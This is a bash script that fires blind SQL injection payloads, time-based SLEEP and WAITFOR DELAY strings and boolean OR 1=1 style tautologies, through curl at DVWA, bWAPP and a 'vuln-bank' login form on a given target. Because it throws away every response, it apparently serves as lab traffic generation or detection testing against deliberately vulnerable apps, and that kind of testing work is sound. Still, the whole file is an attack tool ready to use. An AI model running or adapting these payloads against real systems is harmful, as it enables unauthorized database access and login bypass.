#!/usr/bin/env bash
# Blind SQL injection (time-based and boolean-based)
TARGET="${1:-192.0.2.141}"

# Time-based payloads (MySQL)
TIME_PAYLOADS=(
    "1' AND SLEEP(2)-- -"
    "1' AND (SELECT * FROM (SELECT(SLEEP(2)))a)-- -"
    "1 AND SLEEP(2)-- -"
    "' OR SLEEP(2)-- -"
    "1';SELECT SLEEP(2)-- -"
    "1' WAITFOR DELAY '0:0:2'-- -"
)

# Boolean-based payloads
BOOL_PAYLOADS=(
    "1' AND '1'='1"
    "1' AND '1'='2"
    "1' AND 1=1-- -"
    "1' AND 1=2-- -"
    "1' OR 1=1-- -"
    "' OR 'a'='a"
    "' OR 'a'='b"
)

echo "[SQLI-B] Blind SQLi → $TARGET"

# DVWA blind sqli endpoint
for p in "${TIME_PAYLOADS[@]}" "${BOOL_PAYLOADS[@]}"; do
    ENC=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$p'))" 2>/dev/null || echo "$p")
    curl -sf --connect-timeout 3 --max-time 8 \
         "http://${TARGET}:8081/dvwa/vulnerabilities/sqli_blind/?id=${ENC}&Submit=Submit" \
         --cookie "PHPSESSID=placeholder;security=low" \
         -o /dev/null 2>/dev/null || true
done

# bWAPP SQLi endpoints
for p in "${TIME_PAYLOADS[@]}" "${BOOL_PAYLOADS[@]}"; do
    ENC=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$p'))" 2>/dev/null || echo "$p")
    curl -sf --connect-timeout 3 --max-time 8 \
         "http://${TARGET}:8082/bWAPP/sqli_1.php?title=${ENC}&action=search" \
         -o /dev/null 2>/dev/null || true
    curl -sf --connect-timeout 3 --max-time 8 \
         "http://${TARGET}:8082/bWAPP/sqli_15.php?title=${ENC}&action=search" \
         -o /dev/null 2>/dev/null || true
done

# vuln-bank login blind sqli
for p in "${BOOL_PAYLOADS[@]}"; do
    curl -sf -X POST \
         -H "Content-Type: application/json" \
         --connect-timeout 3 --max-time 8 \
         "http://${TARGET}:8083/login" \
         -d "{\"username\":\"${p}\",\"password\":\"anything\"}" \
         -o /dev/null 2>/dev/null || true
done

echo "[SQLI-B] Done"
